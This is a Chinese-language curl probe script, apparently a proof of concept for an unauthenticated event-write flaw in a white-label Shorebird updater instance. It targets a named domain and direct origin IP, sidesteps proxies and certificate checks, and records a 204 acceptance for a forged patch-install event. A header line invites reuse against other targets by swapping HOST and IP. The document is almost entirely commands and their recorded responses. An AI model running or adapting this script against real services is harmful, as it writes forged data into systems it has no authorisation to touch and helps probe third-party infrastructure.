# Shorebird updater（dart_frog 白标实例）POST /api/v1/patches/events 未鉴权匿名事件写入
# 全流程只读探针 + 一条 benign 事件；对同类目标改 HOST/IP 即可复用

T=https://slot.yongli88.co      # 目标 updater 实例
HOST=slot.yongli88.co
IP=47.243.225.16                # 源站直连 IP（有系统代理时必须 --noproxy '*'）

# 0) 基线：随机路径应为 401/160B，排除兜底 200
curl -sS --noproxy '*' -k --resolve $HOST:443:$IP \
  -o /tmp/nx.txt -w '%{http_code} %{size_download}\n' "$T/api/v1/zzq-nonexistent-i21924"
cat /tmp/nx.txt   # {"code":"user_unauthorized",...}

# 1) spec 是否声明该路径
curl -sS --noproxy '*' -k --resolve $HOST:443:$IP -o /tmp/spec.json -w '%{http_code} %{size_download}\n' "$T/openapi.json"
grep -c 'patches/events' /tmp/spec.json      # 0 → 未声明

# 2) 格式校验探针（app_id 非 UUID）
curl -sS --noproxy '*' -k --resolve $HOST:443:$IP -X POST -H 'Content-Type: application/json' \
  -d '{"event":{"app_id":"i21924-probe-app","arch":"aarch64","client_id":"i21924-benign-client","type":"__patch_download__","patch_number":1,"platform":"android","release_version":"0.0.0-i21924","timestamp":1762900000}}' \
  -w '\n[%{http_code}]\n' "$T/api/v1/patches/events"
# HTTP 400 / 107B
# {"code":"patches_events_invalid_event","message":"The event was rejected.","details":"appId is not a UUID"}

# 3) 合法随机 UUID → 204（服务端不校验 app 是否存在）
curl -sS --noproxy '*' -k --resolve $HOST:443:$IP -X POST -H 'Content-Type: application/json' -D- \
  -d '{"event":{"app_id":"3f2b8c4e-91d7-4a26-8f3e-219240000001","arch":"aarch64","client_id":"i21924-benign-client","type":"__patch_install__","patch_number":1,"platform":"android","release_version":"0.0.0-i21924","timestamp":1762900000,"message":"i21924 benign marker","event_id":"116aca35-9942-408a-afb0-af8f84e7ed32"}}' \
  "$T/api/v1/patches/events"
# HTTP/2 204 No Content
# content-type: text/plain; charset=utf-8
# x-powered-by: Dart with package:dart_frog
# x-cloud-trace-context: ...

# 4) 只读复核（stats 为小时窗口聚合、基数 8.1 亿，单条事件外部不可观测）
curl -sS --noproxy '*' -k --resolve $HOST:443:$IP -H 'Cache-Control: no-cache' "$T/api/v1/stats"
# 200 {"patch_installs":{"value":818420126,"per_second":17.65...,"as_of":"2026-11-11T21:00:00.000Z"}}

# 5) 阴性对照补充：同实例随机/受保护路径一律 401/160B（本例 25 条源码派生路由全部如此）
#    /api/v1/auth、/api/v1/rollout、/api/v1/rollback、/api/v1/organizations/... 等

# ------------------------------------------------------------------
# schema 来源（非臆测）：sh/git clone shorebirdtech/updater
#   library/src/events.rs        -> PatchEvent { app_id, arch, client_id, type, patch_number, platform, release_version, timestamp, message, event_id }
#   library/src/network.rs       -> CreatePatchEventRequest { event: PatchEvent }
# type 取值：__patch_install__ / __patch_install_failure__ / __patch_download__ / __patch_update_failure__
# 服务端错误码对照：
#   400 patches_events_malformed_request_body  (空体)
#   400 patches_events_invalid_event, details="appId is not a UUID"  (字段格式)
#   204 写入被接受（无 body）
#   401 user_unauthorized  (该实例没注册此路由 / 走了别的 vhost)
